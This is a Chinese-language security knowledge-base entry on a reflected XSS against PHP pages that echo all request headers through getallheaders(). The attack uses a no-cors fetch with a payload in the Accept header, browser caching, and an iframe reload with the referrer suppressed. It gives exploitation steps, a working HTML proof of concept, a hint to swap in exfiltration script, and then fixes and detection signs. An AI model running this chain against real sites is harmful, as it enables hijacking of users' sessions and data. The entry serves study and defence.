---
id: web-generic-xss-getallheaders-header-echo-cache-fetch-iframe
title: getallheaders() 原样回显全部请求头的反射 XSS：用 no-cors fetch 把 payload 放进 Accept 头写入浏览器缓存，再由 iframe 二次加载同 URL 命中缓存（meta referrer=never 去掉 Referer）
type: scenario
domain: web
path: web/generic/xss
technique: getallheaders-request-header-echo-cache-replay-xss
tags:
- xss
- php
- getallheaders
- http-header
- reflected-xss
- cache
- fetch
- no-cors
- chromium
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1510
  verified_at: '2026-12-22T07:00:24+08:00'
  notes: 已对照原文核对：getallheaders 回显、Referer 缺失才输出、Pragma cache/Cache-Control max-age、meta referrer=never 与 no-cors fetch Accept 头 + iframe 二次加载命中缓存链均与原文一致
url: /docs/web/generic/xss/web-generic-xss-getallheaders-header-echo-cache-fetch-iframe/
draft: false
kb_aliases:
- getallheaders XSS
- 请求头回显 XSS
- fetch 缓存二次请求 XSS
- Accept 头 XSS
- no-cors fetch 缓存
- 缓存命中反射 XSS
- 全部 HTTP 头输出 XSS
---

## 一句话结论

PHP 页面用 `getallheaders()` 把每个 HTTP 请求头的名和值原样 `echo` 进 HTML，并且只在没有 `Referer` 时输出时，可用“浏览器缓存”把自定义头重放成页面渲染：攻击页先以 `fetch(url, {mode:'no-cors', headers:{'Accept':'...<img src=1 onerror=alert(document.domain)>'}})` 请求一次（`Accept` 是 CORS 安全列表头，无需预检），响应按页面里的 `Cache-Control: max-age=...` 入缓存；随后插入 `<iframe src=同 URL>` 二次加载（攻击页加 `<meta name="referrer" content="never">` 去掉 Referer），浏览器命中缓存把含 payload 的 `Accept` 头回显，`<img onerror>` 在目标源执行。

## 原理

- **回显点**：`foreach (getallheaders() as $name => $value) { echo "$name: $value\n"; }`，仅在 `!isset($_SERVER['HTTP_REFERER'])` 时输出（带 `Referer` 则走 `Bad Referrer!`）；页面响应 `X-XSS-Protection: 0`，默认 `text/html`。
- **为什么用 fetch**：`<img>/<script>/` 导航都不能自定义请求头；`fetch()` 在 `mode:'no-cors'` 下可以发送 CORS 安全列表头，`Accept` 就是其中之一。于是把 payload 放进 `Accept` 的值（原文 `Accept: application/jsona<img src=1 onerror=alert(document.domain)>`，并带 `Content-Type: text/plain`）。
- **为什么还要缓存**：no-cors fetch 的响应是 opaque，攻击页读不到也渲染不了它；但页面先发了 `header('Pragma: cache'); header("Cache-Control: max-age=".(60*60*24*100));`，该响应会被浏览器 HTTP 缓存。攻击页再插 `<iframe src="http://target/xss2.php">` 请求同一 URL 时，浏览器直接命中缓存（沿用第一次请求里带 payload 的 `Accept` 头对应的响应体），回显内容里的 `<img>` 被解析执行。
- **为什么要 meta referrer**：第二次 iframe 加载若带 `Referer`，服务端走 `Bad Referrer!` 分支不输出头；攻击页 `<head>` 里放 `<meta name="referrer" content="never">` 后，同页发出的 fetch 与 iframe 请求都不带 Referer（原文测 Chrome 可用；Firefox 不支持该 meta）。
- **要点**：payload 不在 URL 参数里（URL 不变），而在请求头；缓存把“跨域只能发一次的带自定义头请求”变成能触发页面渲染的二次请求。

## 触发条件

- 服务端（PHP）把请求头（`getallheaders()` 或 `$_SERVER['HTTP_*']`）原样输出到 HTML，无 HTML 编码。
- 响应带可缓存头（`Cache-Control: max-age` 大值、`Pragma: cache`），浏览器愿意缓存该响应。
- 攻击页能发出 `no-cors` 的 fetch 并设置 `Accept` 头（`Accept` 值里的 `<`、`>` 在原环境未触发预检或被浏览器放行——按实测）。
- 目标在带 `Referer` 时拒绝输出（需 `<meta name=referrer content=never>` 一类手段让请求不带 Referer）。
- 浏览器为原文验证的 Chromium（Firefox 不支持 `meta referrer=never`）。

## 利用步骤

1. 直接访问 `xss2.php`：响应是否逐行列出 `Host`、`User-Agent` 等全部请求头；带 `Referer` 再试看是否被拒。
2. 攻击页 `<head>` 里加 `<meta name="referrer" content="never">`。
3. 用 `fetch` 请求目标：`mode:'no-cors'`，headers 设 `Accept: application/jsona<img src=1 onerror=alert(document.domain)>`、`Content-Type: text/plain`。
4. fetch 完成后插入 `<iframe src="目标端点">`，浏览器命中缓存重新加载，响应体回显的 `Accept` 行包含 payload。
5. 确认 `alert(document.domain)`，再换成同源操作/外带脚本。

## PoC

```html
<html>
<head>
<meta name="referrer" content="never">
<script>
var request = new Request('http://target.example/xss2.php', {
  method: 'GET',
  mode: 'no-cors',
  redirect: 'follow',
  headers: new Headers({
    'Content-Type': 'text/plain',
    'Accept': 'application/jsona<img src=1 onerror=alert(document.domain)>'
  })
});
fetch(request).then(function() {
  var f = document.createElement('iframe');
  f.src = 'http://target.example/xss2.php';
  document.body.appendChild(f);
});
</script>
</head>
<body></body>
</html>
```

- 若浏览器的缓存未命中（响应被 `no-store` 或已被清除），iframe 二次请求是普通请求、没有注入头，不会触发。

## 变体与关联

- 变体：任何回显请求头且响应可缓存的端点都可套用；能被 fetch 设置的其他安全列表头（`Accept-Language`、`Content-Language`、`Content-Type` 等）同理。
- 相关：`[[web-generic-xss-request-header-html-attribute-breakout]]`（Referer/UA 回显进属性）、`[[web-generic-xss-livezilla-mobile-accept-language-header]]`（Accept-Language 头回显）、`[[web-generic-xss-ie-query-string-unescaped-reflection]]`（不依赖缓存的 URL 反射）。
- 边界：响应带 `Vary`/`no-store`、或 `Accept` 值中的特殊字符让 fetch 拒绝发送时失效。

## 检测与防御

- 修复：不要把请求头原文输出到 HTML（必须输出时做 HTML 实体编码）；不要用 `Referer` 缺失作为放行条件；debug 输出不要上生产。
- 响应加 `Cache-Control: no-store` 避免被当跳板缓存；加 `X-Content-Type-Options: nosniff`。
- 检测：同一 URL 先出现带 `<`、`>`、`onerror` 的 `Accept` 头请求，随后有同 URL 的 iframe 式请求；`Accept` 值出现 HTML 标签特征。
